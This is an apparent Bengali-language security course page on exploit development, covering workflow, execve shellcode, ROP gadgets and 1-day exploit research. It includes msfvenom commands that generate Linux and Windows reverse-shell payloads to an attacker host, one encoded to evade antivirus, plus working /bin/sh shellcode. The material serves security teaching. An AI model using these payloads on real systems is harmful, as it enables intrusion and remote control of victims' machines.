# ক্লাস ৩১: Exploit Development 🔧

## 📌 এই ক্লাসে যা শিখবেন

- Exploit Development ওয়ার্কফ্লো
- ROP (Return Oriented Programming)
- Shellcode লেখা
- ১-Day Exploit রিসার্চ

---

## ১. Exploit Development ওয়ার্কফ্লো

```
১. Vulnerability বুঝুন (CVE রিপোর্ট, Patch diff)
২. Vulnerable environment সেটআপ
৩. PoC (Proof of Concept) তৈরি
৪. Crash reproduce
৫. Root cause analysis
৬. Exploit develop
৭. Reliability test
৮. Weaponize (Metasploit module)
```

---

## ২. Shellcode

### Linux x86 Shellcode (execve /bin/sh)

```nasm
; execve("/bin/sh", NULL, NULL)
section .text
global _start
_start:
    xor eax, eax        ; eax = 0
    push eax             ; NULL terminator
    push 0x68732f2f      ; "//sh"
    push 0x6e69622f      ; "/bin"
    mov ebx, esp         ; ebx = pointer to "/bin//sh"
    xor ecx, ecx         ; ecx = NULL
    xor edx, edx         ; edx = NULL
    mov al, 11           ; syscall: execve (11)
    int 0x80             ; Execute!
```

### msfvenom Shellcode

```bash
# Linux reverse shell
msfvenom -p linux/x86/shell_reverse_tcp LHOST=IP LPORT=4444 -b '\x00' -f c

# Windows reverse shell
msfvenom -p windows/shell_reverse_tcp LHOST=IP LPORT=4444 -b '\x00' -f c

# Encoded (AV bypass)
msfvenom -p windows/meterpreter/reverse_tcp LHOST=IP LPORT=4444 -e x86/shikata_ga_nai -i 5 -b '\x00' -f c
```

---

## ৩. ROP (Return Oriented Programming)

```
DEP enable থাকলে Stack এ shellcode execute হয় না।
ROP → বিদ্যমান code fragments (gadgets) চেইন করে arbitrary code execute।

Gadgets = existing code এ "ret" দিয়ে শেষ হওয়া ছোট টুকরো

ROP Chain উদাহরণ:
gadget1: pop eax; ret        → eax = value
gadget2: pop ebx; ret        → ebx = value
gadget3: mov [eax], ebx; ret → মেমোরিতে লেখা
...
→ VirtualProtect() কল করে DEP disable!
```

```bash
# ROP Gadgets খোঁজা
ROPgadget --binary vuln_app
ropper --file vuln_app

# mona.py (Immunity Debugger)
!mona rop -m module.dll
```

---

## ৪. ১-Day Exploit Research

```
১-Day = known vulnerability এর জন্য exploit লেখা

পদক্ষেপ:
├── CVE Details পড়ুন (NVD, advisories)
├── Patch diff দেখুন (কী ফিক্স হয়েছে)
├── Vulnerable version সেটআপ করুন
├── PoC খুঁজুন (GitHub, Exploit-DB)
├── PoC বুঝুন ও modify করুন
└── নিজের exploit লিখুন

রিসোর্স:
├── Exploit-DB / SearchSploit
├── GitHub CVE repositories
├── PacketStorm Security
└── HackerOne disclosed reports
```

---

## ✅ চেকলিস্ট

- [ ] Exploit development workflow বুঝি
- [ ] বেসিক shellcode কনসেপ্ট জানি
- [ ] ROP কনসেপ্ট বুঝি
- [ ] ১-Day exploit research পদ্ধতি জানি

---

[⬅️ আগের ক্লাস](class-30.md) | [➡️ পরবর্তী ক্লাস: ক্লাস ৩২ — Active Directory Attacks](class-32.md)
